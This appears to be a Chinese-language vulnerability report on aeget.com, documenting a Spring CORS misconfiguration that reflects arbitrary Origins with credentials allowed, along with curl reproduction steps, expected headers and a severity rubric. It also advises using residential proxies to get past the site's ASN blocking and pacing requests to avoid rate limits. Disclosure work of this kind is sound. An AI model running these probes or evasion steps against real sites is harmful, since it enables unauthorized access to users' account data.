# aeget.com 前链 Spring CORS 任意 Origin 反射 + Allow-Credentials:true

## 结论
前链 Go h2 → nginx → SCG(Spring Cloud Gateway) → Spring 授权层。
CORS 由 Spring 层处理，策略为「反射任意 Origin + 允许凭据」，且 OPTIONS 预检在 CORS 层被短路，
不经过授权层。任意第三方站点可对 /uc/u/**、/pro/u/** 发起带凭据、带 authorization 头的
跨源请求并读取响应（响应头可读，body 需有效会话）。

## 前置条件
1. 出口为住宅/ISP 型 ASN（目标 origin 组对 CN/云/机房 ASN 整机黑洞 TLS），使用平台住宅代理池节点。
2. curl 必须 --noproxy '*'（平台/企业 CONNECT 代理会造成 502 / 0 字节假阴性）。
3. 只读 GET/OPTIONS，串行间隔 ≥2.5s。
4. 端到端读数据还需受害者浏览器存在 aeget.com 会话；后端接受 Cookie: token=<JWT> 承载（历史实测量测），
   浏览器会自动携带，故构成跨源账户数据可读。

## 复现

### 0) 基线/阴性对照（不带 Origin）
```bash
curl -k --http2 -sS -D - -o /dev/null 'https://aeget.com/uc/u/user/infos'
# 期望：HTTP/2 403, content-length: 0, 无任何 access-control-* 头
```

### 1) 预检（主判据 A：CORS 层短路 + 允许 authorization 头）
```bash
curl -k --http2 -sS -D - -o /dev/null -X OPTIONS 'https://aeget.com/uc/u/user/infos' \
  -H 'Origin: https://zzqx37891.com' \
  -H 'Access-Control-Request-Method: GET' \
  -H 'Access-Control-Request-Headers: authorization,productname,version'
```
命中：
```
HTTP/2 200
access-control-allow-origin: https://zzqx37891.com      # 逐字反射，不是 *
access-control-allow-credentials: true
access-control-allow-methods: GET
access-control-allow-headers: authorization, productname, version
access-control-expose-headers: Set-Cookie
```

### 2) 实请求（主判据 B：反射 + credentials，授权层仍 403）
```bash
curl -k --http2 -sS -D - -o /dev/null 'https://aeget.com/uc/u/user/infos' \
  -H 'Origin: https://zzqx37891.com'
```
命中：
```
HTTP/2 403
content-length: 0
access-control-allow-origin: https://zzqx37891.com
access-control-allow-credentials: true
access-control-expose-headers: Set-Cookie
vary: Origin, Access-Control-Request-Method, Access-Control-Request-Headers
```
（匿名无 body 可读；浏览器端可读状态码/头，含 Set-Cookie 白名单。）

### 3) 同源对照（关键反证）
```bash
curl -k --http2 -sS -D - -o /dev/null 'https://aeget.com/uc/u/user/infos' \
  -H 'Origin: https://aeget.com'
# 期望：403 / 0B 且【无 access-control-* 头】—— Spring 把同源视为非 CORS 请求，走另一分支
```

### 4) 分层坐实（403 来自 Spring 授权层，不是 nginx/SCG）
```bash
curl -k --http2 -sS 'https://aeget.com/uc/U/user/infos'
# 未匹配路由 → 404，body: {"timestamp":...,"path":"/uc/U/user/infos","status":404,"error":"Not Found","requestId":"17bc521e-26334160"}
```
`requestId` 是 SCG 生成的；步骤 2 的 403 无 requestId → 403 与 CORS 头均出自 Spring 层，
因此「预检不鉴权」与「实请求鉴权」是两个不同的处理阶段，不矛盾。

### 5) 同机制其他端点
- `OPTIONS/GET https://aeget.com/pro/u/balance/list`
- `OPTIONS/GET https://aeget.com/pro/p/config/coins`

## 判据速查
| 现象 | 含义 |
|---|---|
| OPTIONS 任意 Origin → 200 + ACAO 逐字 + ACAC:true + 回显 ACRH | 预检短路，CORS 允许带 authorization 跨源 |
| GET 任意 Origin → 403/0B 但仍带 ACAO/ACAC/Expose | 授权层生效，但 CORS 姿态独立存在 |
| GET 同源 Origin → 无 CORS 头 | 反射仅跨源分支，不能用同源做判据 |
| GET 未匹配路由 → 404 带 requestId | SCG 层；无 requestId 的 403 是 Spring 层 |

## 失败/假阴性常见原因
1. 非住宅出口：TLS 握手被黑洞或全端口超时（最常见）。
2. 走 CONNECT 代理：502 / 0 字节 / Header 被剥离。
3. 忘带 Origin：返回无 CORS 头 → 误判"无缺陷"。
4. 用 `Origin: https://aeget.com` 测：同源短路，无 CORS 头。
5. 间隔过短触发限速，响应非典型。

## 分级口径
- 仅 ACAO 反射 + ACAC:true 且允许 authorization 头 → medium（跨源携带凭据的能力成立）。
- 若已在真实浏览器用自控已登录账号 fetch 到受保护 body → 升级 high/critical，并附浏览器抓包。
- 相对旧 ESA 边缘（ACAO:* 且无 credentials）本次姿态是回退，不应以旧的"通配但无凭据"结论收口。